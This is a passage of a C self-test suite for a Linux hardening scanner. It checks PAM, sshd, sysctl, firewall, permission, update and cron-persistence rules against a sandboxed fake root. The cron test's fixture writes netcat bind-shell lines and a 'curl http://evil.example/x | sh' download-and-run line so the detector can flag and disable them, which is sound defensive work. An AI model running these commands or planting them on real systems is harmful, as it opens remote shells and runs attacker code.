    CHECK(scan_has_status(it, F_FAIL, "顺序错误"));
    /* 无 pam_unix.so 锚行：三行齐全也无法判定顺序，scan 判顺序错误；
     * fix 大声失败，不静默成功。 */
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth required pam_faillock.so preauth silent deny=5 unlock_time=900\n"
           "auth [default=die] pam_faillock.so authfail deny=5 unlock_time=900\n"
           "auth sufficient pam_faillock.so authsucc\n"
           "auth requisite pam_deny.so\n");
    CHECK(scan_has_status(it, F_FAIL, "顺序错误"));
    CHECK(fix_returns(it, 1));
    /* 完整 fix 周期：FAIL → fix+commit → PASS；三行落位且 success
     * 保持 1（deep10 B-P0-1：EV 含 authsucc 时 success=1 跳 authfail
     * 落 authsucc；升 2 落 pam_deny 全机锁死，旧断言把 bug 钉成规格） */
    vwfile("/etc/pam.d/common-auth",
           "auth required pam_env.so\n"
           "auth [success=1 default=ignore] pam_unix.so nullok\n"
           "auth requisite pam_deny.so\n");
    CHECK(scan_has_fail(it));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/pam.d/common-auth");
    CHECK(c && strstr(c, "pam_faillock.so preauth silent deny=5 unlock_time=900"));
    CHECK(c && strstr(c, "[default=die] pam_faillock.so authfail deny=5 unlock_time=900"));
    CHECK(c && strstr(c, "auth sufficient pam_faillock.so authsucc"));
    CHECK(c && strstr(c, "[success=1 default=ignore] pam_unix.so") && !strstr(c, "success=2"));
    free(c);
    set_cfg("[profile.effective]\n"
            "checks.pam_lockout.expected_values.faillock_preauth =\n"
            "checks.pam_lockout.expected_values.faillock_authfail =\n"
            "checks.pam_lockout.expected_values.faillock_authsucc =\n");
}

/* ================= Q10 pam_unix_hardening ================= */
static void test_cp19_q10_pam_unix(void)
{
    const struct check_item *it = find_item("pam_unix_hardening");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\nchecks.pam_unix_hardening.expected_values.nullok = absent\n");
    vwfile("/etc/pam.d/common-auth",
           "auth\t[success=1 default=ignore]\tpam_unix.so nullok\n"
           "auth\trequisite\tpam_deny.so\n");
    vwfile("/etc/pam.d/common-password",
           "password\t[success=1 default=ignore]\tpam_unix.so obscure use_authtok yescrypt\n");
    CHECK(scan_has_status(it, F_FAIL, "common-auth：pam_unix.so 带 nullok"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *c = vread("/etc/pam.d/common-auth");
    CHECK(c && !strstr(c, "nullok") && strstr(c, "pam_deny.so"));
    free(c);
    /* deep12 A-P1-4：profile 仍含 nullok 判 FAIL，fix 同步剥除 */
    vmkdir("/usr/share/pam-configs", 0755);
    vwfile("/usr/share/pam-configs/unix",
           "Name: Unix authentication\n"
           "Default: yes\n"
           "Auth:\n"
           "\t[success=end default=ignore]\tpam_unix.so nullok\n");
    CHECK(scan_has_status(it, F_FAIL, "pam-auth-update"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[profile.effective]\nchecks.pam_unix_hardening.expected_values.nullok =\n");
}

/* ================= Q11/Q12 sysctl ================= */
static void test_cp19_q11_q12_sysctl(void)
{
    const struct check_item *it = find_item("sysctl");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies = 1\n"
            "checks.sysctl.expected_values.net.ipv4.ip_forward = 0\n");
    /* scan 读宿主 /proc/sys 实时值：不断言固定 PASS——scan_sysctl 没有
     * 逐键 PASS 行，只有聚合 "N 个内核参数全部符合基线"，且聚合受整条
     * 基线影响。只断言每键判定与宿主实际值一致：相符则无该键 FAIL 行，
     * 不符则有 "key = 实际值（目标 期望）" FAIL 行。 */
    char buf[64] = "";
    FILE *f = fopen("/proc/sys/net/ipv4/tcp_syncookies", "r");
    if (f) { if (fgets(buf, sizeof(buf), f)) { char *nl = strchr(buf, '\n'); if (nl) *nl = '\0'; } fclose(f); }
    if (strcmp(buf, "1") == 0)
        CHECK(!scan_has(it, "net.ipv4.tcp_syncookies = "));
    else {
        char *needle = str_fmt("net.ipv4.tcp_syncookies = %s（目标 1）", buf);
        CHECK(scan_has_status(it, F_FAIL, needle));
        free(needle);
    }
    buf[0] = '\0';
    f = fopen("/proc/sys/net/ipv4/ip_forward", "r");
    if (f) { if (fgets(buf, sizeof(buf), f)) { char *nl = strchr(buf, '\n'); if (nl) *nl = '\0'; } fclose(f); }
    if (strcmp(buf, "0") == 0)
        CHECK(!scan_has(it, "net.ipv4.ip_forward = "));
    else {
        char *needle = str_fmt("net.ipv4.ip_forward = %s（目标 0）", buf);
        CHECK(scan_has_status(it, F_FAIL, needle));
        free(needle);
    }
    /* 纯函数：基线条目与当前值的比对（含 '?' 可选与 ">=" 目标写法） */
    int opt = 0;
    CHECK(ccs_test_sysctl_entry_ok("net.ipv4.tcp_syncookies=1", "1", NULL) == 1);
    CHECK(ccs_test_sysctl_entry_ok("net.ipv4.tcp_syncookies=1", "0", NULL) == 0);
    CHECK(ccs_test_sysctl_entry_ok("net.ipv4.ip_forward=0", "0", NULL) == 1);
    CHECK(ccs_test_sysctl_entry_ok("kernel.yama.ptrace_scope=>=1", "2", NULL) == 1);
    CHECK(ccs_test_sysctl_entry_ok("kernel.yama.ptrace_scope=>=1", "0", NULL) == 0);
    CHECK(ccs_test_sysctl_entry_ok("?kernel.apparmor_restrict_unprivileged_unconfined=1", "1", &opt) == 1);
    CHECK(opt == 1);
    set_cfg("[profile.effective]\n"
            "checks.sysctl.expected_values.net.ipv4.tcp_syncookies =\n"
            "checks.sysctl.expected_values.net.ipv4.ip_forward =\n");
}

/* ================= Q13 firewall ================= */
static void test_cp19_q13_firewall(void)
{
    const struct check_item *it = find_item("firewall");
    CHECK(it != NULL);
    if (!it) return;
    char *stub = spath("q13stub");
    mkdir_p(stub, 0755);
    char *script = str_fmt("#!/bin/sh\nd=\"%s\"\n"
        "if [ \"$1\" = \"status\" ]; then\n"
        "  if [ \"$2\" = \"verbose\" ]; then\n"
        "    if [ -f \"$d/active\" ]; then printf 'Status: active\\nDefault: deny (incoming), allow (outgoing), disabled (routed)\\nLogging: on\\n'; else printf 'Status: inactive\\nDefault: deny (incoming), allow (outgoing), disabled (routed)\\nLogging: on\\n'; fi\n"
        "  else\n"
        "    if [ -f \"$d/active\" ]; then echo \"Status: active\"; else echo \"Status: inactive\"; fi\n"
        "  fi\n"
        "  exit 0\n"
        "fi\nexit 0\n", stub);
    char *up = str_fmt("%s/ufw", stub);
    write_script(up, script);
    free(up);
    free(script);
    vwfile("/etc/default/ufw", "IPV6=yes\n");
    char *saved = m2_path_push(stub);
    char *active = str_fmt("%s/active", stub);
    wfile(active, "");
    CHECK(scan_status(it) == F_PASS);
    CHECK(scan_has_status(it, F_PASS, "ufw 已启用"));
    remove(active);
    free(active);
    CHECK(scan_has_status(it, F_FAIL, "ufw 未启用"));
    m2_path_restore(saved);
    spath_release(stub);
}

/* ================= Q14 permissions ================= */
static void test_cp19_q14_permissions(void)
{
    const struct check_item *it = find_item("permissions");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\nchecks.permissions.expected_values./etc/shadow = 640\n");
    /* A-P2-3：基线文件缺失即 FAIL，夹具补齐全表（passwd/group 已在
     * 共享根），只留 shadow 0644 为靶；否则 fix 后因缺失不收敛。 */
    vwfile("/etc/gshadow", "root:*::\n"); vchmod("/etc/gshadow", 0640);
    vwfile("/etc/crontab", "# crontab\n"); vchmod("/etc/crontab", 0644);
    vwfile("/etc/ssh/sshd_config", "PermitRootLogin no\n");
    vchmod("/etc/ssh/sshd_config", 0644);
    vwfile("/etc/sudoers", "root ALL=(ALL) ALL\n"); vchmod("/etc/sudoers", 0440);
    vchmod("/etc/passwd", 0644); vchmod("/etc/group", 0644);
    vchmod("/etc/shadow", 0644);
    CHECK(scan_has_status(it, F_FAIL, "/etc/shadow 权限 0644"));
    real_fix_ok(it);
    if (geteuid() == 0) {
        CHECK(scan_status(it) == F_PASS);
    } else {
        /* 非 root：chmod 须收敛（下行模式断言），属主无权 chown
         * 仍如实 FAIL，不降级掩盖。 */
        CHECK(scan_status(it) == F_FAIL);
        CHECK(scan_has_status(it, F_FAIL, "属主"));
        CHECK(!scan_has_status(it, F_FAIL, "宽于基线"));
    }
    char *p = vpath("/etc/shadow");
    struct stat st;
    CHECK(stat(p, &st) == 0 && (st.st_mode & 07777) == 0640);
    free(p);
    set_cfg("[profile.effective]\nchecks.permissions.expected_values./etc/shadow =\n");
}

/* ================= Q15/Q16 services_deny ================= */
static void test_cp19_q15_q16_services_deny(void)
{
    const struct check_item *it = find_item("services_deny");
    CHECK(it != NULL);
    if (!it) return;
    if (eng_probe()->svc != SVC_SYSTEMD) {
        /* 非 systemd 宿主：只断言 fix 前置返回 2（本 VM 为 systemd，走完整段） */
        CHECK(fix_returns(it, 2));
        return;
    }
    set_cfg("[linux.services]\ndeny_services = apache2 vsftpd\n");
    /* Q15 apache2：启用 → FAIL；fix 落 marker → PASS */
    {
        char *stub = spath("q15stub");
        mkdir_p(stub, 0755);
        write_stateful_systemctl(stub);
        char *saved = m2_path_push(stub);
        CHECK(scan_has_status(it, F_FAIL, "apache2"));
        real_fix_ok(it);
        CHECK(scan_status(it) == F_PASS);
        m2_path_restore(saved);
        spath_release(stub);
    }
    /* Q16 vsftpd：同流程（独立桩目录，避免 Q15 的 marker 串扰） */
    {
        char *stub = spath("q16stub");
        mkdir_p(stub, 0755);
        write_stateful_systemctl(stub);
        char *saved = m2_path_push(stub);
        CHECK(scan_has_status(it, F_FAIL, "vsftpd"));
        real_fix_ok(it);
        CHECK(scan_status(it) == F_PASS);
        m2_path_restore(saved);
        spath_release(stub);
    }
    set_cfg("[linux.services]\ndeny_services =\n");
}

/* ================= Q17 unattended_upgrades ================= */
static void test_cp19_q17_unattended(void)
{
    const struct check_item *it = find_item("unattended_upgrades");
    CHECK(it != NULL);
    if (!it) return;
    /* 宿主未装 unattended-upgrades，用 dpkg-query 桩报已安装，避免
     * scan 在包检查一步就 FAIL（与文件判定无关） */
    char *stub = spath("q17stub");
    mkdir_p(stub, 0755);
    char *dp = str_fmt("%s/dpkg-query", stub);
    write_script(dp,
                 "#!/bin/sh\n"
                 "if [ \"$3\" = \"unattended-upgrades\" ]; then echo \"install ok installed\"; fi\n"
                 "exit 0\n");
    free(dp);
    char *saved = m2_path_push(stub);
    /* apt-get 桩：real_fix_ok 的 PKG_INSTALL 步走 PATH 上的 apt-get，
     * 桩返回 0 使真实提交只改沙箱文件、不动宿主。 */
    char *ap = str_fmt("%s/apt-get", stub);
    write_script(ap, "#!/bin/sh\nexit 0\n");
    free(ap);
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists = 1\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade = 1\n");
    /* 仅注释行含 "1" → FAIL */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "// APT::Periodic::Update-Package-Lists \"1\";\n"
           "// APT::Periodic::Unattended-Upgrade \"1\";\n");
    CHECK(scan_has_status(it, F_FAIL, "Update-Package-Lists"));
    /* 值为 "0" → FAIL */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"0\";\n"
           "APT::Periodic::Unattended-Upgrade \"0\";\n");
    CHECK(scan_has_status(it, F_FAIL, "Update-Package-Lists=\"0\""));
    /* fix dry-run 排队 FS_WRITE 精确两行 */
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "FS_WRITE") && strstr(capbuf, "20auto-upgrades"));
        free(capbuf);
    }
    /* 精确行 → PASS */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\";\n"
           "APT::Periodic::Unattended-Upgrade \"1\";\n");
    CHECK(scan_status(it) == F_PASS);
    /* fix 只改两行：其他设置保留、重复旧行去重、收敛 PASS（审查 P1：
     * 旧实现整文件覆写且写死 "1"）。 */
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Download-Upgradeable-Packages \"1\";\n"
           "APT::Periodic::Update-Package-Lists \"0\";\n"
           "APT::Periodic::Update-Package-Lists \"0\";\n"
           "APT::Periodic::Unattended-Upgrade \"0\";\n"
           "APT::Periodic::AutocleanInterval \"7\";\n");
    CHECK(scan_has_fail(it));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    {
        char *c = vread("/etc/apt/apt.conf.d/20auto-upgrades");
        CHECK(c && strstr(c, "APT::Periodic::Download-Upgradeable-Packages \"1\";"));
        CHECK(c && strstr(c, "APT::Periodic::AutocleanInterval \"7\";"));
        int n_upl = 0, n_uu = 0;
        for (const char *p = c; p && (p = strstr(p, "APT::Periodic::Update-Package-Lists")) != NULL; p++, n_upl++)
            ;
        for (const char *p = c; p && (p = strstr(p, "APT::Periodic::Unattended-Upgrade")) != NULL; p++, n_uu++)
            ;
        CHECK(n_upl == 1 && n_uu == 1);
        free(c);
    }
    /* EV 生效：期望值改为 "0" 时 fix 写 "0" 而非写死 "1"。 */
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists = 0\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade = 0\n");
    vwfile("/etc/apt/apt.conf.d/20auto-upgrades",
           "APT::Periodic::Update-Package-Lists \"1\";\n"
           "APT::Periodic::Unattended-Upgrade \"1\";\n");
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    {
        char *c = vread("/etc/apt/apt.conf.d/20auto-upgrades");
        CHECK(c && strstr(c, "APT::Periodic::Update-Package-Lists \"0\";"));
        CHECK(c && strstr(c, "APT::Periodic::Unattended-Upgrade \"0\";"));
        free(c);
    }
    m2_path_restore(saved);
    spath_release(stub);
    set_cfg("[profile.effective]\n"
            "checks.unattended_upgrades.expected_values.Update-Package-Lists =\n"
            "checks.unattended_upgrades.expected_values.Unattended-Upgrade =\n");
}

/* ================= Q18 apt_sources + updates ================= */
static void test_cp19_q18_sources_updates(void)
{
    const struct check_item *it = find_item("apt_sources");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/apt/sources.list",
           "deb http://deb.debian.org/debian bookworm main\n"
           "deb http://security.debian.org/ bookworm-security main\n");
    CHECK(scan_has_status(it, F_PASS, "软件源无异常"));
    CHECK(!scan_has_fail(it));

    const struct check_item *itu = find_item("updates");
    CHECK(itu != NULL);
    if (!itu) return;
    /* apt-get / apt-mark 桩：以状态文件控制 Inst 行数 */
    char *stub = spath("q18stub");
    mkdir_p(stub, 0755);
    char *apt = str_fmt("%s/apt-get", stub);
    char *script = str_fmt("#!/bin/sh\ncat \"%s/inst.txt\"\nexit 0\n", stub);
    write_script(apt, script);
    free(apt);
    free(script);
    char *mark = str_fmt("%s/apt-mark", stub);
    write_script(mark, "#!/bin/sh\nexit 0\n");
    free(mark);
    char *inst = str_fmt("%s/inst.txt", stub);
    char *saved = m2_path_push(stub);
    wfile(inst, "");
    CHECK(scan_has_status(itu, F_PASS, "无待安装更新"));
    wfile(inst, "Inst libfoo [1.0]\nInst libbar [2.0]\n");
    CHECK(scan_has_status(itu, F_FAIL, "存在待安装更新 2 个"));
    m2_path_restore(saved);
    free(inst);
    spath_release(stub);
}

/* ================= Q19 media_files ================= */
static void test_cp19_q19_media(void)
{
    const struct check_item *it = find_item("media_files");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.files]\nmedia_scan_dirs = /home\n");
    vwfile("/home/alice/song.mp3", "x");
    CHECK(scan_has_status(it, F_FAIL, "song.mp3"));
    char *p = vpath("/home/alice/song.mp3");
    remove(p);
    free(p);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[linux.files]\nmedia_scan_dirs =\n");
}

/* ================= Q20 prohibited_software ================= */
static void test_cp19_q20_prohibited(void)
{
    const struct check_item *it = find_item("prohibited_software");
    CHECK(it != NULL);
    if (!it) return;
    char *stub = spath("q20stub");
    mkdir_p(stub, 0755);
    char *dp = str_fmt("%s/dpkg-query", stub);
    char *script = str_fmt("#!/bin/sh\ncat \"%s/dpkg.txt\"\nexit 0\n", stub);
    write_script(dp, script);
    free(dp);
    free(script);
    char *list = str_fmt("%s/dpkg.txt", stub);
    char *saved = m2_path_push(stub);
    wfile(list, "");
    CHECK(scan_status(it) == F_PASS);
    wfile(list, "aisleriot install ok installed\nwireshark install ok installed\n");
    CHECK(scan_has_status(it, F_FAIL, "aisleriot"));
    CHECK(scan_has_status(it, F_FAIL, "wireshark"));
    m2_path_restore(saved);
    free(list);
    spath_release(stub);
}

/* ================= Q21 persistence_cron netcat 后门 ================= */
static void test_cp19_q21_nc_backdoor(void)
{
    const struct check_item *it = find_item("persistence_cron");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\n");
    vwfile("/etc/crontab",
           "* * * * * root /usr/bin/nc -l -p 4444 -e /bin/sh\n"
           "*/5 * * * * root ncat -l 4444 -e /bin/bash\n"
           "* * * * * root /tmp/nc -l -p 5555 -e /bin/sh\n"
           "* * * * * root /tmp/evil.sh\n"
           "* * * * * root curl http://evil.example/x | sh\n"
           "* * * * * root /usr/bin/nc -z 10.0.0.1 80\n"
           "# * * * * * root /usr/bin/nc -l -p 9999 -e /bin/sh\n");
    vwfile("/tmp/nc", "x");
    vwfile("/tmp/evil.sh", "x");
    CHECK(scan_has_status(it, F_FAIL, "netcat 后门 cron 行"));
    CHECK(scan_has(it, "nc -l -p 4444 -e /bin/sh"));
    CHECK(scan_has_status(it, F_FAIL, "可疑 cron 行"));
    /* 良性探针与已注释行不报（审查 P1：nc -z 探针曾被当后门注释停用；
     * 注释行曾导致 fix 后复扫仍 FAIL、永不收敛）。 */
    CHECK(!scan_has(it, "10.0.0.1"));
    CHECK(!scan_has(it, "9999"));
    /* fix 只 dry-run 断言排队（pkill 永不真实提交）：终止进程 +
     * 隔离二进制 + 注释停用 cron 条目 */
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "pkill"));
        CHECK(capbuf && strstr(capbuf, "QUARANTINE"));
        /* deep13 B：cron 文件单趟 FS_WRITE 重写（非 cp 注释停用） */
        CHECK(capbuf && strstr(capbuf, "FS_WRITE"));
        /* 发行版自带 /usr/bin/nc 不隔离，只隔离非系统目录副本（审查 P1） */
        CHECK(capbuf && strstr(capbuf, "/tmp/nc"));
        CHECK(capbuf && !strstr(capbuf, "QUARANTINE /usr/bin/nc"));
        /* pkill -f 的模式是 ERE：路径里的 '.' 须转义，不误杀无关进程 */
        CHECK(capbuf && strstr(capbuf, "evil\\.sh"));
        free(capbuf);
    }
    /* 收敛：已按 fix 输出注释停用后的 crontab 复扫必须 PASS（良性探针
     * 保留在内，仍不报）。 */
    vwfile("/etc/crontab",
           "# * * * * * root /usr/bin/nc -l -p 4444 -e /bin/sh\n"
           "# */5 * * * * root ncat -l 4444 -e /bin/bash\n"
           "# * * * * * root /tmp/nc -l -p 5555 -e /bin/sh\n"
           "# * * * * * root /tmp/evil.sh\n"
           "# * * * * * root curl http://evil.example/x | sh\n"
           "* * * * * root /usr/bin/nc -z 10.0.0.1 80\n");
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[core]\ndestructive = false\n");
}

/* ================= Q22 svc_config ================= */
static void test_cp19_q22_svc_config(void)
{
    const struct check_item *it = find_item("svc_config");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[profile.effective]\nchecks.svc_config.expected_values.PermitRootLogin = no\n");
    /* prohibit-password 明确不接受 → FAIL */
    vwfile("/etc/ssh/sshd_config",
           "PermitRootLogin prohibit-password\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    CHECK(scan_has_status(it, F_FAIL, "PermitRootLogin=prohibit-password"));
    /* 仅注释行 → 缺失按 FAIL（sshd 默认 prohibit-password 生效） */
    vwfile("/etc/ssh/sshd_config",
           "#PermitRootLogin no\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    CHECK(scan_has_status(it, F_FAIL, "未显式设置"));
    /* no → PASS；fix 闭环（宿主有 /usr/sbin/sshd 时只 dry-run 断言，
     * 因 fix 会排队针对宿主配置的 sshd -t VALIDATE） */
    vwfile("/etc/ssh/sshd_config",
           "PermitRootLogin prohibit-password\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    if (!eng_exists("/usr/sbin/sshd")) {
        real_fix_ok(it);
        CHECK(scan_status(it) == F_PASS);
        char *c = vread("/etc/ssh/sshd_config");
        CHECK(c && strstr(c, "PermitRootLogin no"));
        free(c);
    } else {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "FS_SET") && strstr(capbuf, "PermitRootLogin no"));
        free(capbuf);
    }
    vwfile("/etc/ssh/sshd_config",
           "PermitRootLogin no\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    CHECK(scan_status(it) == F_PASS);
    /* Include 展开（审查 P1）：drop-in 在 Include 处先行，生效值以它为准；
     * 只读主文件会误判。主文件先 Include、后写 no，drop-in 写 yes → 生效 yes → FAIL，
     * 并指明生效文件；fix 的 FS_SET 须落在 drop-in 上（只改主文件无效）。 */
    vmkdir("/etc/ssh/sshd_config.d", 0755);
    vwfile("/etc/ssh/sshd_config.d/50-test.conf", "PermitRootLogin yes\n");
    vwfile("/etc/ssh/sshd_config",
           "Include /etc/ssh/sshd_config.d/*.conf\n"
           "PermitRootLogin no\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    CHECK(scan_has_status(it, F_FAIL, "PermitRootLogin=yes"));
    CHECK(scan_has(it, "sshd_config.d/50-test.conf"));
    {
        struct txn_round *rd = NULL;
        char *capbuf = NULL; size_t caplen = 0;
        FILE *ms = NULL;
        struct txn *t = mk_txn_log(it->id, 1, &capbuf, &caplen, &ms, &rd);
        CHECK(t != NULL);
        if (t) {
            CHECK(it->fix(t) == 0);
            CHECK(txn_commit(t) == 0);
            txn_free(t);
        }
        txn_round_end(rd);
        fclose(ms);
        CHECK(capbuf && strstr(capbuf, "sshd_config.d/50-test.conf: PermitRootLogin no"));
        CHECK(capbuf && !strstr(capbuf, "sshd_config: PermitRootLogin"));
        free(capbuf);
    }
    /* 反向：drop-in 写 no、主文件写 yes → 生效 no → PASS。 */
    vwfile("/etc/ssh/sshd_config.d/50-test.conf", "PermitRootLogin no\n");
    vwfile("/etc/ssh/sshd_config",
           "Include /etc/ssh/sshd_config.d/*.conf\n"
           "PermitRootLogin yes\n"
           "PermitEmptyPasswords no\n"
           "X11Forwarding no\n"
           "MaxAuthTries 4\n");
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[profile.effective]\nchecks.svc_config.expected_values.PermitRootLogin =\n");
}

/* ================= B2：required_software 必需软件正向验证 =================
 * 注册表新增项（M7 步骤 09 的 Linux 正向验证第三项；此前 --only
 * required_software 直接退出 1）。覆盖：未声明 WARN 未验证、不误报 FAIL；dpkg 已装
 * PASS；/usr/bin 同名可执行体回退 PASS；缺失 FAIL；fix 恒返回 2
 * （不自动 apt 安装）；Debian 12 Answer Key Penalties 1“Chromium 已删”
 * 此前无正向检查可验，现由本项覆盖。 */
static void test_cp19_required_software(void)
{
    const struct check_item *it = find_item("required_software");
    CHECK(it != NULL);
    if (!it) return;
    /* 未声明（scenario 与 profile EV 均无，显式清 EV 隔离 generic
     * 路径）：WARN 未验证（A-P1-5，旧 INFO PASS 过期；cp-debian
     * 已预声明 chromium EV），不误报 FAIL。 */
    set_cfg("[scenario]\nrequired_software =\n"
            "[profile.effective]\n"
            "checks.required_software.expected_values.required_software =\n");
    /* deep25 A-P2-1：显式空声明 = 空基线 PASS。 */
    CHECK(scan_status(it) == F_PASS);
    CHECK(scan_has_status(it, F_PASS, "已显式声明为空"));
    /* U4：handtool 只有同名可执行体、dpkg 未登记 → WARN 区分证据，
     * 不得报“包已安装”；且须为可执行普通文件。 */
    vwfile("/usr/bin/handtool", "#!/bin/sh\n");
    vchmod("/usr/bin/handtool", 0755);
    set_cfg("[scenario]\nrequired_software = handtool missing-pkg\n");
    CHECK(scan_has_status(it, F_WARN, "必需软件 handtool：dpkg 未登记，但同名可执行体存在"));
    CHECK(!scan_has_status(it, F_PASS, "必需软件 handtool：包已安装"));
    CHECK(scan_has_status(it, F_FAIL, "必需软件 missing-pkg 未安装"));
    CHECK(scan_status(it) == F_FAIL);
    /* 假 dpkg：chromium 已装（沙箱把 dpkg 管理目录指到夹具） */
    if (eng_exists("/usr/bin/dpkg-query")) {
        vwfile("/var/lib/dpkg/status",
               "Package: chromium\nStatus: install ok installed\nPriority: optional\n"
               "Section: web\nMaintainer: x\nArchitecture: amd64\nVersion: 1.0\nDescription: x\n\n");
        vmkdir("/var/lib/dpkg/info", 0755);
        vmkdir("/var/lib/dpkg/updates", 0755);
        set_cfg("[scenario]\nrequired_software = chromium\n");
        CHECK(scan_has_status(it, F_PASS, "必需软件 chromium：包已安装（dpkg 已登记）"));
        CHECK(scan_status(it) == F_PASS);
        char *p = vpath("/var/lib/dpkg/status");
        remove(p);
        free(p);
    }
    char *h = vpath("/usr/bin/handtool");
    remove(h);
    free(h);
    /* fix 不自动安装：恒返回 2（跳过） */
    set_cfg("[scenario]\nrequired_software = missing-pkg\n");
    CHECK(fix_returns(it, 2));
    set_cfg("[scenario]\nrequired_software =\n");
}

void run_m2_cp19_selftests(void)
{
    char tmpl[] = "/tmp/ccs-m2cp19-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m2_cp19: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    g_devnull = fopen("/dev/null", "w");
    if (!g_devnull) g_devnull = fopen("/dev/null", "w");

    setup_vroot();

    test_cp19_q01_q02_mapping();
    test_cp19_q03_users();
    test_cp19_q04_admins();
    test_cp19_q05_weak_passwords();
    test_cp19_q06_group_members();
    test_cp19_q07_pass_min_days();
    test_cp19_q08_pwquality();
    test_cp19_q09_pam_lockout();
    test_cp19_q10_pam_unix();
    test_cp19_q11_q12_sysctl();
    test_cp19_q13_firewall();
    test_cp19_q14_permissions();
    test_cp19_q15_q16_services_deny();
    test_cp19_q17_unattended();
    test_cp19_q18_sources_updates();
    test_cp19_q19_media();
    test_cp19_q20_prohibited();
    test_cp19_q21_nc_backdoor();
    test_cp19_q22_svc_config();
    test_cp19_required_software();

    /* 清理：恢复中性配置，释放 fake root，避免污染后续自测组 */
    set_cfg("[core]\ndestructive = false\nquarantine_enabled = true\n"
            "[linux.accounts]\nknown_passwords =\n"
            "[linux.password]\ndefault_new_password =\nweak_password_mode =\n"
            "[linux.services]\ndeny_services =\n"
            "[linux.network]\nexpected_listen_ports =\n"
            "[linux.files]\nmedia_scan_dirs =\nforensics_evidence_saved =\n"
            "[scenario]\nrequired_services =\nrequired_software =\n");
    unsetenv("CCS_AUDIT_ROOT");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    /* P2-35：组沙箱必须清理（旧 runner 成功跑完也泄漏 /tmp 残留）。 */
    if (rm_rf(g_sandbox) != 0)
        fprintf(stderr, "selftest: 清理沙箱失败：%s\n", g_sandbox);
    printf("selftest_m2_cp19: PASS %d / FAIL %d\n", g_pass, g_fail);
    if (g_devnull) fclose(g_devnull);
}

int m2_cp19_selftest_failures(void)
{
    return g_fail;
}
